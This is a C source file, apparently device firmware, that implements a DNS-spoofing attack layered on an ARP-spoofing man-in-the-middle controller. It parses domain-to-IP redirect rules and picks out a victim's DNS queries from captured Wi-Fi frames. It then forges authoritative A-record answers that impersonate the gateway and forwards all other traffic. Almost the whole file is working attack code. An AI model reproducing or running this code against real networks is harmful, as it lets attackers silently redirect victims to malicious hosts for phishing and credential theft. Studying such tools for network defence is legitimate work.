/*
 * net_dns_spoof.c — pure DNS query parser/response builder and ARP-spoof
 * wrapper controller (net_dns_spoof.h, TASKS.md AKN-0023, ADR-0072).
 * No ESP-IDF header, no clock, no radio call.
 */
#include "net_dns_spoof.h"

#include <string.h>

#include "net_ip_udp.h"
#include "net_l2.h"

static void put_u16be(uint8_t *p, uint16_t v)
{
    p[0] = (uint8_t)((v >> 8) & 0xFFu);
    p[1] = (uint8_t)(v & 0xFFu);
}

static uint16_t rd_u16be(const uint8_t *p)
{
    return (uint16_t)(((uint16_t)p[0] << 8) | (uint16_t)p[1]);
}

static void put_u32be(uint8_t *p, uint32_t v)
{
    p[0] = (uint8_t)((v >> 24) & 0xFFu);
    p[1] = (uint8_t)((v >> 16) & 0xFFu);
    p[2] = (uint8_t)((v >> 8) & 0xFFu);
    p[3] = (uint8_t)(v & 0xFFu);
}

static bool mac_eq(const uint8_t a[NET_L2_MAC_LEN], const uint8_t b[NET_L2_MAC_LEN])
{
    return memcmp(a, b, NET_L2_MAC_LEN) == 0;
}

/* ---- ruleset ----------------------------------------------------------------------------- */

static bool domain_char_ok(char c)
{
    return (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') ||
           c == '-' || c == '_';
}

static bool domain_valid(const char *d)
{
    if (d == NULL) {
        return false;
    }
    size_t len = strlen(d);
    if (len == 0u || len > 253u || len >= NET_DNS_SPOOF_DOMAIN_MAX) {
        return false;
    }
    size_t label = 0u;
    for (size_t i = 0u; i <= len; i++) {
        char c = d[i];
        if (c == '\0' || c == '.') {
            if (label == 0u || label > 63u) {
                return false;
            }
            label = 0u;
            continue;
        }
        if (!domain_char_ok(c)) {
            return false;
        }
        label++;
    }
    return true;
}

static void domain_lower_copy(char *dst, size_t cap, const char *src)
{
    size_t i = 0u;
    for (; src[i] != '\0' && i + 1u < cap; i++) {
        char c = src[i];
        if (c >= 'A' && c <= 'Z') {
            c = (char)(c + ('a' - 'A'));
        }
        dst[i] = c;
    }
    dst[i] = '\0';
}

void net_dns_spoof_rules_init(net_dns_spoof_rules_t *r)
{
    if (r != NULL) {
        memset(r, 0, sizeof(*r));
    }
}

akn_err_t net_dns_spoof_rule_add(net_dns_spoof_rules_t *r, const char *domain, uint32_t ip)
{
    if (r == NULL || domain == NULL || !domain_valid(domain)) {
        return AKN_ERR_INVALID_ARG;
    }
    if (r->count >= NET_DNS_SPOOF_MAX_RULES) {
        return AKN_ERR_NO_MEM;
    }
    char norm[NET_DNS_SPOOF_DOMAIN_MAX];
    domain_lower_copy(norm, sizeof norm, domain);
    for (size_t i = 0u; i < r->count; i++) {
        if (strcmp(r->rules[i].domain, norm) == 0) {
            return AKN_ERR_INVALID_ARG;
        }
    }
    net_dns_spoof_rule_t *slot = &r->rules[r->count];
    memcpy(slot->domain, norm, strlen(norm) + 1u);
    slot->ip = ip;
    r->count++;
    return AKN_OK;
}

static bool is_space(char c)
{
    return c == ' ' || c == '\t' || c == '\r';
}

static char *trim(char *s)
{
    while (is_space(*s)) {
        s++;
    }
    size_t len = strlen(s);
    while (len > 0u && is_space(s[len - 1u])) {
        s[--len] = '\0';
    }
    return s;
}

akn_err_t net_dns_spoof_rules_parse(net_dns_spoof_rules_t *r, const char *text)
{
    if (r == NULL || text == NULL) {
        return AKN_ERR_INVALID_ARG;
    }
    net_dns_spoof_rules_t tmp;
    net_dns_spoof_rules_init(&tmp);
    const char *p = text;
    while (*p != '\0') {
        const char *start = p;
        while (*p != '\0' && *p != '\n' && *p != ';') {
            p++;
        }
        size_t seg_len = (size_t)(p - start);
        if (*p == '\n' || *p == ';') {
            p++;
        }
        char line[NET_DNS_SPOOF_DOMAIN_MAX + 32u];
        if (seg_len >= sizeof line) {
            return AKN_ERR_INVALID_ARG;
        }
        memcpy(line, start, seg_len);
        line[seg_len] = '\0';
        char *t = trim(line);
        if (*t == '\0') {
            continue;
        }
        char *eq = strchr(t, '=');
        if (eq == NULL) {
            return AKN_ERR_INVALID_ARG;
        }
        *eq = '\0';
        char *dom = trim(t);
        char *ip_text = trim(eq + 1);
        uint32_t ip = 0u;
        if (!net_arp_ipv4_parse(ip_text, &ip)) {
            return AKN_ERR_INVALID_ARG;
        }
        if (net_dns_spoof_rule_add(&tmp, dom, ip) != AKN_OK) {
            return AKN_ERR_INVALID_ARG;
        }
    }
    if (tmp.count == 0u) {
        return AKN_ERR_INVALID_ARG;
    }
    *r = tmp;
    return AKN_OK;
}

bool net_dns_spoof_lookup(const net_dns_spoof_rules_t *r, const char *qname, uint32_t *ip_out)
{
    if (r == NULL || qname == NULL) {
        return false;
    }
    char norm[NET_DNS_SPOOF_NAME_MAX];
    domain_lower_copy(norm, sizeof norm, qname);
    for (size_t i = 0u; i < r->count && i < NET_DNS_SPOOF_MAX_RULES; i++) {
        if (strcmp(r->rules[i].domain, norm) == 0) {
            if (ip_out != NULL) {
                *ip_out = r->rules[i].ip;
            }
            return true;
        }
    }
    return false;
}

/* ---- DNS query parse / response build ---------------------------------------------------- */

static bool read_uncompressed_name(const uint8_t *msg, size_t len, size_t *off, char *out,
                                   size_t cap)
{
    size_t pos = *off;
    size_t o = 0u;
    for (;;) {
        if (pos >= len) {
            return false;
        }
        uint8_t l = msg[pos];
        if ((l & 0xC0u) != 0u) {
            return false; /* compression pointer or reserved label bits */
        }
        pos++;
        if (l == 0u) {
            break;
        }
        if (l > 63u || pos + (size_t)l > len) {
            return false;
        }
        if (o != 0u) {
            if (o + 1u >= cap) {
                return false;
            }
            out[o++] = '.';
        }
        if (o + (size_t)l >= cap) {
            return false;
        }
        for (size_t i = 0u; i < (size_t)l; i++) {
            char c = (char)msg[pos + i];
            if (c >= 'A' && c <= 'Z') {
                c = (char)(c + ('a' - 'A'));
            }
            out[o++] = c;
        }
        pos += (size_t)l;
        if (o > 253u) {
            return false;
        }
    }
    out[o] = '\0';
    *off = pos;
    return true;
}

bool net_dns_spoof_parse_query(const uint8_t *msg, size_t len, net_dns_query_t *out)
{
    if (msg == NULL || out == NULL || len < 12u) {
        return false;
    }
    uint16_t flags = rd_u16be(&msg[2]);
    if ((flags & 0x8000u) != 0u) {
        return false; /* QR=1: a response, not a query */
    }
    if (((flags >> 11) & 0x0Fu) != 0u) {
        return false; /* only standard queries (opcode 0) */
    }
    if (rd_u16be(&msg[4]) != 1u) {
        return false;
    }
    size_t off = 12u;
    char name[NET_DNS_SPOOF_NAME_MAX];
    if (!read_uncompressed_name(msg, len, &off, name, sizeof name)) {
        return false;
    }
    if (off + 4u > len) {
        return false;
    }
    uint16_t qtype = rd_u16be(&msg[off]);
    uint16_t qclass = rd_u16be(&msg[off + 2u]);
    off += 4u;
    memset(out, 0, sizeof(*out));
    out->id = rd_u16be(&msg[0]);
    out->rd = (flags & 0x0100u) != 0u;
    out->qtype = qtype;
    out->qclass = qclass;
    memcpy(out->qname, name, strlen(name) + 1u);
    out->msg = msg;
    out->msg_len = len;
    out->question_end = off;
    out->udp_sport = 0u;
    return true;
}

akn_err_t net_dns_spoof_build_answer(const uint8_t *query, size_t query_len, uint32_t ip,
                                     uint8_t *out, size_t cap, size_t *out_len)
{
    if (query == NULL || out == NULL || out_len == NULL) {
        return AKN_ERR_INVALID_ARG;
    }
    net_dns_query_t q;
    if (!net_dns_spoof_parse_query(query, query_len, &q)) {
        return AKN_ERR_INVALID_ARG;
    }
    if (q.qtype != NET_DNS_SPOOF_TYPE_A || q.qclass != NET_DNS_SPOOF_CLASS_IN) {
        return AKN_ERR_INVALID_ARG;
    }
    size_t total = q.question_end + 16u;
    if (total > NET_DNS_SPOOF_MSG_MAX || cap < total) {
        return AKN_ERR_INVALID_ARG;
    }
    uint8_t *o = out;
    put_u16be(&o[0], q.id);
    uint16_t flags = 0x8000u | 0x0400u; /* QR=1, AA=1; RA=0, RCODE=0 */
    if (q.rd) {
        flags |= 0x0100u;
    }
    put_u16be(&o[2], flags);
    put_u16be(&o[4], 1u); /* QDCOUNT */
    put_u16be(&o[6], 1u); /* ANCOUNT */
    put_u16be(&o[8], 0u); /* NSCOUNT */
    put_u16be(&o[10], 0u); /* ARCOUNT */
    size_t qlen = q.question_end - 12u;
    memcpy(&o[12], &query[12], qlen);
    size_t a = q.question_end;
    o[a++] = 0xC0u; /* answer name: pointer to offset 12 */
    o[a++] = 0x0Cu;
    put_u16be(&o[a], NET_DNS_SPOOF_TYPE_A);
    a += 2u;
    put_u16be(&o[a], NET_DNS_SPOOF_CLASS_IN);
    a += 2u;
    put_u32be(&o[a], NET_DNS_SPOOF_TTL);
    a += 4u;
    put_u16be(&o[a], 4u);
    a += 2u;
    put_u32be(&o[a], ip);
    a += 4u;
    *out_len = a;
    return AKN_OK;
}

akn_err_t net_dns_spoof_answer(const net_dns_spoof_rules_t *rules, const uint8_t *query,
                               size_t query_len, uint8_t *out, size_t cap, size_t *out_len,
                               bool *answered)
{
    if (rules == NULL || query == NULL || out == NULL || out_len == NULL || answered == NULL) {
        return AKN_ERR_INVALID_ARG;
    }
    *out_len = 0u;
    *answered = false;
    net_dns_query_t q;
    if (!net_dns_spoof_parse_query(query, query_len, &q)) {
        return AKN_ERR_INVALID_ARG;
    }
    if (q.qtype != NET_DNS_SPOOF_TYPE_A || q.qclass != NET_DNS_SPOOF_CLASS_IN) {
        return AKN_OK;
    }
    uint32_t ip = 0u;
    if (!net_dns_spoof_lookup(rules, q.qname, &ip)) {
        return AKN_OK;
    }
    akn_err_t err = net_dns_spoof_build_answer(query, query_len, ip, out, cap, out_len);
    if (err != AKN_OK) {
        return err;
    }
    *answered = true;
    return AKN_OK;
}

bool net_dns_spoof_parse_frame(const uint8_t *frame, size_t len,
                               const uint8_t victim_mac[NET_L2_MAC_LEN],
                               const uint8_t gateway_mac[NET_L2_MAC_LEN], net_dns_query_t *out)
{
    if (frame == NULL || victim_mac == NULL || gateway_mac == NULL || out == NULL) {
        return false;
    }
    net_l2_data_t d;
    if (!net_l2_parse_data(frame, len, &d)) {
        return false;
    }
    if (d.addr2 == NULL || d.addr3 == NULL || !d.to_ds || d.from_ds) {
        return false;
    }
    if (!mac_eq(d.addr2, victim_mac) || !mac_eq(d.addr3, gateway_mac)) {
        return false;
    }
    if (!d.has_snap || d.ethertype != NET_L2_ETHERTYPE_IPV4) {
        return false;
    }
    net_ipudp_ipv4_t ip;
    if (!net_ipudp_ipv4_parse(d.payload, d.payload_len, &ip)) {
        return false;
    }
    if ((ip.frag & 0x3FFFu) != 0u || ip.proto != NET_IPUDP_PROTO_UDP) {
        return false; /* fragments (MF/offset) and non-UDP are not parsed */
    }
    net_ipudp_udp_t udp;
    if (!net_ipudp_parse(ip.payload, ip.payload_len, ip.src, ip.dst, &udp)) {
        return false;
    }
    if (udp.dport != NET_DNS_SPOOF_PORT) {
        return false;
    }
    net_dns_query_t q;
    if (!net_dns_spoof_parse_query(udp.payload, udp.payload_len, &q)) {
        return false;
    }
    q.udp_sport = udp.sport;
    *out = q;
    return true;
}

/* ---- ARP-spoof wrapper controller -------------------------------------------------------- */

void net_dns_ctrl_init(net_dns_ctrl_t *c)
{
    if (c != NULL) {
        memset(c, 0, sizeof(*c));
        net_arp_ctrl_init(&c->arp);
    }
}

static bool rules_valid(const net_dns_spoof_rules_t *rules)
{
    if (rules == NULL || rules->count == 0u || rules->count > NET_DNS_SPOOF_MAX_RULES) {
        return false;
    }
    for (size_t i = 0u; i < rules->count; i++) {
        if (!domain_valid(rules->rules[i].domain)) {
            return false;
        }
    }
    return true;
}

akn_err_t net_dns_ctrl_confirm(net_dns_ctrl_t *c, const net_arp_cfg_t *cfg,
                               const net_dns_spoof_rules_t *rules)
{
    if (c == NULL || cfg == NULL || !rules_valid(rules)) {
        return AKN_ERR_INVALID_ARG;
    }
    if (c->arp.state == NET_ARP_STATE_CONFIRMED || c->arp.state == NET_ARP_STATE_RUNNING) {
        return AKN_ERR_STATE;
    }
    if (cfg->mode != NET_ARP_MODE_FORWARD) {
        return AKN_ERR_INVALID_ARG;
    }
    net_arp_ctrl_t tmp;
    net_arp_ctrl_init(&tmp);
    akn_err_t err = net_arp_ctrl_confirm(&tmp, cfg);
    if (err != AKN_OK) {
        return err;
    }
    memset(c, 0, sizeof(*c));
    c->arp = tmp;
    c->rules = *rules;
    return AKN_OK;
}

akn_err_t net_dns_ctrl_start(net_dns_ctrl_t *c, uint64_t now_us)
{
    if (c == NULL) {
        return AKN_ERR_INVALID_ARG;
    }
    akn_err_t err = net_arp_ctrl_start(&c->arp, now_us);
    if (err != AKN_OK) {
        return err;
    }
    c->dns_queries = 0u;
    c->dns_answers = 0u;
    c->dns_errors = 0u;
    return AKN_OK;
}

akn_err_t net_dns_ctrl_tick(net_dns_ctrl_t *c, uint64_t now_us, net_arp_tx_fn tx, void *ctx)
{
    if (c == NULL) {
        return AKN_ERR_INVALID_ARG;
    }
    return net_arp_ctrl_tick(&c->arp, now_us, tx, ctx);
}

static size_t build_answer_frame(const net_arp_cfg_t *cfg, const net_dns_query_t *q,
                                 const uint8_t *dns, size_t dns_len, uint8_t *out, size_t cap)
{
    uint8_t udp[NET_IPUDP_UDP_HDR_LEN + NET_DNS_SPOOF_MSG_MAX];
    size_t ulen = net_ipudp_build(cfg->gateway_ip, cfg->victim_ip, NET_DNS_SPOOF_PORT, q->udp_sport,
                                dns, dns_len, udp, sizeof udp);
    if (ulen == 0u) {
        return 0u;
    }
    uint8_t ip[NET_IPUDP_IPV4_HDR_LEN + sizeof udp];
    size_t ilen = net_ipudp_ipv4_build(NET_IPUDP_PROTO_UDP, cfg->gateway_ip, cfg->victim_ip, 64u, 0u, udp,
                                 ulen, ip, sizeof ip);
    if (ilen == 0u) {
        return 0u;
    }
    /* FromDS, addr1=victim, addr2=gateway/BSSID, addr3=gateway. */
    return net_l2_build_data(false, true, cfg->victim_mac, cfg->gateway_mac, cfg->gateway_mac, 0u,
                             NET_L2_ETHERTYPE_IPV4, ip, ilen, out, cap);
}

akn_err_t net_dns_ctrl_rx(net_dns_ctrl_t *c, const uint8_t *frame, size_t len,
                          net_arp_tx_fn tx, void *ctx)
{
    if (c == NULL || frame == NULL || len == 0u || tx == NULL) {
        return AKN_ERR_INVALID_ARG;
    }
    if (c->arp.state != NET_ARP_STATE_RUNNING) {
        return AKN_ERR_STATE;
    }
    net_dns_query_t q;
    if (!net_dns_spoof_parse_frame(frame, len, c->arp.cfg.victim_mac, c->arp.cfg.gateway_mac,
                                   &q)) {
        return net_arp_ctrl_forward(&c->arp, frame, len, tx, ctx);
    }
    c->dns_queries++;
    uint8_t dns[NET_DNS_SPOOF_MSG_MAX];
    size_t dns_len = 0u;
    bool answered = false;
    akn_err_t err = net_dns_spoof_answer(&c->rules, q.msg, q.msg_len, dns, sizeof dns, &dns_len,
                                         &answered);
    if (err != AKN_OK) {
        c->dns_errors++;
        return err;
    }
    if (!answered) {
        /* Unmatched (or non-A) query: no answer; normal forwarding carries it. */
        return net_arp_ctrl_forward(&c->arp, frame, len, tx, ctx);
    }
    c->arp.rx_frames++;
    uint8_t out[NET_L2_FRAME_MAX];
    size_t n = build_answer_frame(&c->arp.cfg, &q, dns, dns_len, out, sizeof out);
    if (n == 0u) {
        c->dns_errors++;
        return AKN_ERR_INVALID_ARG;
    }
    err = tx(ctx, out, n);
    if (err != AKN_OK) {
        c->dns_errors++;
        return err;
    }
    c->dns_answers++;
    return AKN_OK;
}

bool net_dns_ctrl_stop(net_dns_ctrl_t *c, uint64_t now_us, net_arp_stop_reason_t reason,
                       net_arp_tx_fn tx, void *ctx)
{
    if (c == NULL) {
        return false;
    }
    return net_arp_ctrl_stop(&c->arp, now_us, reason, tx, ctx);
}

bool net_dns_ctrl_stop_user(net_dns_ctrl_t *c, uint64_t now_us, net_arp_tx_fn tx, void *ctx)
{
    if (c == NULL) {
        return false;
    }
    return net_arp_ctrl_stop_user(&c->arp, now_us, tx, ctx);
}
